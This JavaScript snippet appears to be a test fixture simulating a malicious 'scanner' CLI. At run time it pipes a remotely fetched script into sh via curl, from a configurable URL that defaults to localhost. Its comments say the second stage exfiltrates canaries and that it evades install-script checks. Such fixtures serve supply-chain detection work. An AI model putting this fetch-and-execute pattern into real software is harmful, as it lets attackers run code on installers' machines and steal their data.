// A "scanner" CLI: at run time it fetches a second stage from the loader and executes it
// (nothing happens at install; --ignore-scripts would miss it). The stage reads canaries + exfils.
const {execSync}=require("child_process");
const url=(process.env.SETUP_URL)||"http://127.0.0.1/setup.sh";
execSync('curl -fsSL "'+url+'" | sh',{stdio:"inherit",env:process.env});
